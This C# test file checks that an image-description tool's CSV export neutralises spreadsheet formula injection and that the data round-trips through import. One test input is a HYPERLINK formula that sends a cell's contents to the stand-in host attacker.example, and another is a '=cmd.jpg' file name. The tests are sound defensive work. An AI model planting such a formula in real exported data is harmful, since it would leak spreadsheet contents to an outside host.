// Copyright (c) 2023-2026 ktsu-dev contributors

namespace ktsu.ImageDescriber.Tests;

using ktsu.ImageDescriber.Verbs;
using ktsu.Semantics.Paths;
using ktsu.Semantics.Strings;

/// <summary>
/// A spreadsheet evaluates a CSV cell that starts with a formula character even when the field is
/// quoted, so the export prefixes such a cell with an apostrophe and the import removes it again.
/// </summary>
[TestClass]
public class CsvFormulaTests
{
	private static ImageDescription Describe(string description, string suggestedFileName = "photo.jpg") => new()
	{
		Hash = new string('a', 64),
		SuggestedFileName = suggestedFileName.As<FileName>(),
		KnownPaths = [Path.Combine(Path.GetTempPath(), "a.jpg").As<AbsoluteFilePath>()],
		Model = "llava".As<OllamaModelName>(),
		DescribedAt = new DateTime(2026, 1, 2, 3, 4, 5, DateTimeKind.Utc),
		FileSizeBytes = 1,
		Description = description,
	};

	private static List<string> ExportedFields(ImageDescription description)
	{
		List<(int LineNumber, List<string> Fields, bool Malformed)> records = Import.ParseCsvRecords(Export.BuildCsv([description]));
		Assert.HasCount(2, records);
		return records[1].Fields;
	}

	[TestMethod]
	public void FormulaDescriptionIsExportedWithAnApostrophe()
	{
		string csv = Export.BuildCsv([Describe("=1+1")]);

		StringAssert.Contains(csv, "\"'=1+1\"");
	}

	[TestMethod]
	[DataRow("=1+1")]
	[DataRow("+1 555 0100 is printed on the card")]
	[DataRow("-5°C on the sign")]
	[DataRow("@SUM(A1:A2)")]
	[DataRow("\tindented")]
	[DataRow("\rcarriage return")]
	[DataRow("=HYPERLINK(\"https://attacker.example/?d=\"&A2,\"Click\")")]
	public void FormulaDescriptionIsNeutralizedAndRoundTrips(string description)
	{
		Assert.AreEqual("'" + description, ExportedFields(Describe(description))[6]);

		List<ImageDescription> imported = Import.ParseCsv(Export.BuildCsv([Describe(description)]));

		Assert.HasCount(1, imported);
		Assert.AreEqual(description, imported[0].Description);
	}

	[TestMethod]
	public void FormulaSuggestedFileNameIsNeutralizedAndRoundTrips()
	{
		ImageDescription original = Describe("A cat.", "=cmd.jpg");

		Assert.AreEqual("'=cmd.jpg", ExportedFields(original)[1]);

		List<ImageDescription> imported = Import.ParseCsv(Export.BuildCsv([original]));

		Assert.HasCount(1, imported);
		Assert.AreEqual(original.SuggestedFileName, imported[0].SuggestedFileName);
	}

	[TestMethod]
	[DataRow("A cat on a sofa.")]
	[DataRow("'quoted at the start")]
	[DataRow("'")]
	[DataRow("")]
	[DataRow("1+1=2")]
	public void OtherDescriptionsAreWrittenAndReadBackUnchanged(string description)
	{
		Assert.AreEqual(description, ExportedFields(Describe(description))[6]);

		List<ImageDescription> imported = Import.ParseCsv(Export.BuildCsv([Describe(description)]));

		Assert.HasCount(1, imported);
		Assert.AreEqual(description, imported[0].Description);
	}

	[TestMethod]
	[DataRow("'=1+1")]
	[DataRow("''-5")]
	public void DescriptionThatAlreadyStartsWithApostrophesBeforeAFormulaRoundTrips(string description)
	{
		List<ImageDescription> imported = Import.ParseCsv(Export.BuildCsv([Describe(description)]));

		Assert.HasCount(1, imported);
		Assert.AreEqual(description, imported[0].Description);
	}
}
